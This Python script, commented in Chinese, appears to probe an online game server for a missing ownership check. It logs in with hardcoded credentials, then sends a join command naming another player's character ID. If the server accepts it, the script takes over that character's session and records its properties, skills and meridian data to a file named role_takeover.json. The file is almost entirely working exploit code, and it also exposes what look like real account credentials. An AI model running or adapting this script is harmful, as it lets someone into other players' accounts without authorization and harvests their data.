# -*- coding: utf-8 -*-
"""验证 cmd6 进服是否校验角色归属；若未校验则采集该高等级角色的只读数据。

只发读命令：39 属性、365 经脉树(short id)、340 技能推送随进服自动下发。
不修改目标角色任何数据，结束发 217 正常退出。
"""
from __future__ import annotations

import argparse
import json
import os
import struct
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from zjh_game_client import (  # noqa: E402
    CHANNEL, DEFAULT_HOST, DEFAULT_PORT, GameSession, auth_login, save, sstr,
)

USER, PWD, ACC, ROLE = "tongtong", "guo200173", 1131608296, 1131608296


def p277(account_id: int, password: str) -> bytes:
    return (struct.pack(">h", -1) + bytes([1, 9, 0, 64]) + sstr(CHANNEL)
            + struct.pack(">i", account_id) + sstr(password))


def p6(account_id: int, password: str, role_id: int) -> bytes:
    return (bytes([1, 9, 0, 0x61]) + sstr(CHANNEL)
            + struct.pack(">i", account_id) + sstr(password)
            + struct.pack(">i", role_id))


def main(argv=None) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=DEFAULT_HOST)
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    ap.add_argument("--role-id", type=int, required=True)
    ap.add_argument("--out", default="role_takeover.json")
    ap.add_argument("--read", action="store_true",
                    help="cmd7 成功后继续发读命令采集")
    args = ap.parse_args(argv)
    t0 = time.time()

    def mark(txt):
        print("[%5.1fs] %s" % (time.time() - t0, txt), flush=True)

    if not auth_login(args.host, args.port, USER, PWD):
        print("auth no reply")
        return 1
    s = GameSession(args.host, args.port, verbose=False).connect()
    frames: list[dict] = []
    out = {"targetRole": args.role_id, "frames": frames}
    try:
        s.send(277, p277(ACC, PWD))
        rec = s.wait_for(277, 10)
        if not (rec and rec["payload"][:1] == b"\x01"):
            print("277 failed", rec["payload"].hex() if rec else "timeout")
            return 2
        s.send(20)
        rec = s.wait_for(20, 6)
        out["role_list_hex"] = rec["payload"].hex() if rec else None
        mark("277/20 ok")

        s.send(6, p6(ACC, PWD, args.role_id))
        deadline = time.time() + 5.0
        cmd7 = None
        while time.time() < deadline:
            rec = s.recv_frame(timeout=0.8)
            if not rec:
                continue
            cmd = rec.get("cmd")
            frames.append({"cmd": cmd, "len": len(rec["payload"]),
                           "hex": rec["payload"].hex()})
            if cmd == 7:
                cmd7 = rec["payload"]
                mark("cmd7 %dB result=%d" % (len(cmd7), cmd7[0]))
                break
        if cmd7 is None:
            mark("no cmd7 (timeout)")
            save(args.out, out)
            return 3
        out["cmd7_result"] = cmd7[0]
        out["cmd7_hex"] = cmd7.hex()
        if cmd7[0] != 0:
            mark("join refused result=%d" % cmd7[0])
            save(args.out, out)
            return 0

        # 进服成功，场景就绪后服务端会补推技能/任务/背包
        s.send(10)
        frames.extend({"cmd": f["cmd"], "len": len(f["payload"]),
                       "hex": f["payload"].hex()} for f in s.pump(3.0))
        mark("scene ready, push cmds=%s" %
             sorted({f["cmd"] for f in frames if f["cmd"]}))

        if args.read:
            for label, cmd, payload, wait in (
                ("props", 39, b"", 3.0),
                ("nerve_100", 365, struct.pack(">h", 100), 3.0),
                ("nerve_0", 365, struct.pack(">h", 0), 2.0),
                ("skills", 340, b"", 2.0),
            ):
                s.send(cmd, payload)
                deadline = time.time() + wait
                got = []
                while time.time() < deadline:
                    rec = s.recv_frame(timeout=0.7)
                    if not rec:
                        continue
                    got.append({"cmd": rec["cmd"], "len": len(rec["payload"]),
                                "hex": rec["payload"].hex()})
                    frames.append(got[-1])
                    if rec["cmd"] in (cmd, 306):
                        break
                out[label] = got
                mark("%s -> %s" % (label, [(g["cmd"], g["len"]) for g in got]))

        s.send(217)
        time.sleep(0.3)
        save(args.out, out)
        mark("saved %s" % args.out)
        return 0
    finally:
        s.close()


if __name__ == "__main__":
    raise SystemExit(main())
